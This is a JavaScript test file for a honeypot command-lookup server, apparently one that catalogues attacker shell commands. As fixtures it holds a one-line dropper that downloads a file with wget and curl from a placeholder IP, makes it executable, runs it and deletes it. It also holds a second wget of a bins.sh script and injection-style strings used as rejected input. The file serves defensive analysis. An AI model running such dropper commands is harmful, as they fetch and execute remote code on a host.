const { test, describe } = require('node:test');
const assert = require('node:assert/strict');
const { createHash } = require('node:crypto');

const { parseLookup, programsIn, programTotals } = require('../lib/command-lookup');
const { normalizeCommand } = require('../lib/normalize');
const { MITRE_SIGNATURES } = require('../lib/mitre');

const HASH = 'a'.repeat(64);
const programs = (command) => [...programsIn(command)].sort();

describe('parseLookup', () => {
  test('takes a hash, and optionally a template hash and a program', () => {
    assert.deepEqual(parseLookup({ sha256: HASH }), { sha256: HASH, template: null, program: null });
    assert.deepEqual(parseLookup({ sha256: HASH.toUpperCase(), template: HASH, program: 'wget' }), {
      sha256: HASH,
      template: HASH,
      program: 'wget',
    });
  });

  test('refuses anything that is not a hash, a typed command above all', () => {
    for (const sha256 of [undefined, '', 'uname -a', 'a'.repeat(63), 'a'.repeat(65), `${'a'.repeat(63)}g`, [HASH, HASH], { x: HASH }]) {
      assert.ok(parseLookup({ sha256 }).error, `accepted ${JSON.stringify(sha256)}`);
    }
    assert.ok(parseLookup({ sha256: HASH, template: 'uname -a' }).error);
  });

  test('refuses a program that is not shaped like one', () => {
    for (const program of ['', 'rm -rf', "x'; --", 'a'.repeat(33), '../x', ['ls'], '__proto__']) {
      assert.ok(parseLookup({ sha256: HASH, program }).error, `accepted ${JSON.stringify(program)}`);
    }
  });
});

describe('programsIn', () => {
  test('finds every program in a one-line dropper, once each', () => {
    assert.deepEqual(
      programs('cd /tmp || cd /run; wget http://1.2.3.4/ssh; curl -O http://1.2.3.4/ssh; chmod 777 ssh; sh ssh; rm -rf ssh; rm -rf ssh.1'),
      ['cd', 'chmod', 'curl', 'rm', 'sh', 'wget']
    );
  });

  test('reads inside $( ) but does not take the variable for a program', () => {
    // The most-run script here is a dozen of these; counting them as names
    // would claim 21,000 runs of `uptime` that were `cat`.
    assert.deepEqual(programs('uptime=$(cat /proc/uptime 2>/dev/null); arch=$(uname -m); D=/tmp ls'), ['cat', 'ls', 'uname']);
  });

  test('does not read quoted text as commands', () => {
    assert.deepEqual(programs(`echo 'x; wget y'; echo "a; curl b"`), ['echo']);
  });

  test('looks through sudo, busybox and a path', () => {
    assert.deepEqual(programs('sudo wget x; busybox tftp y; /bin/./uname -a'), ['tftp', 'uname', 'wget']);
  });

  test('stays fast on a payload', () => {
    const started = performance.now();
    programsIn(`echo ${'"\'('.repeat(100_000)}`);
    assert.ok(performance.now() - started < 200);
  });
});

describe('programTotals', () => {
  test('adds up attempts, not distinct commands', () => {
    const totals = programTotals([
      { command: 'uname -a', total: '10' },
      { command: 'uname -m; uname -r; id', total: 5 },
      { command: null, total: 99 },
      { command: 'id', total: null },
    ]);
    assert.equal(totals.get('uname'), 15);
    assert.equal(totals.get('id'), 5);
    assert.equal(totals.get('constructor'), undefined);
  });
});

describe('what the site shares with this server', () => {
  test('replacing the address is all it takes to match a stored template', () => {
    // frontend/src/lib/shell/lookup.js hashes the command with this one rule
    // applied. If normalizeCommand changes how it writes an address, the
    // template lookup quietly stops matching; this is what notices.
    const typed = 'wget http://198.51.100.7/bins.sh';
    const asTheSiteDoes = typed.replace(/\b(?:\d{1,3}\.){3}\d{1,3}\b/g, '<IP>');
    const hash = (s) => createHash('sha256').update(s).digest('hex');
    assert.equal(hash(asTheSiteDoes), hash(normalizeCommand(typed)));
  });

  test('every technique pattern survives being sent as source and flags', () => {
    for (const { id, patterns } of MITRE_SIGNATURES) {
      for (const p of patterns) {
        const { source, flags } = JSON.parse(JSON.stringify({ source: p.source, flags: p.flags }));
        const copy = new RegExp(source, flags);
        assert.equal(String(copy), String(p), id);
        // A sticky or global pattern would keep state between tests.
        assert.match(flags, /^i?$/, id);
      }
    }
  });
});
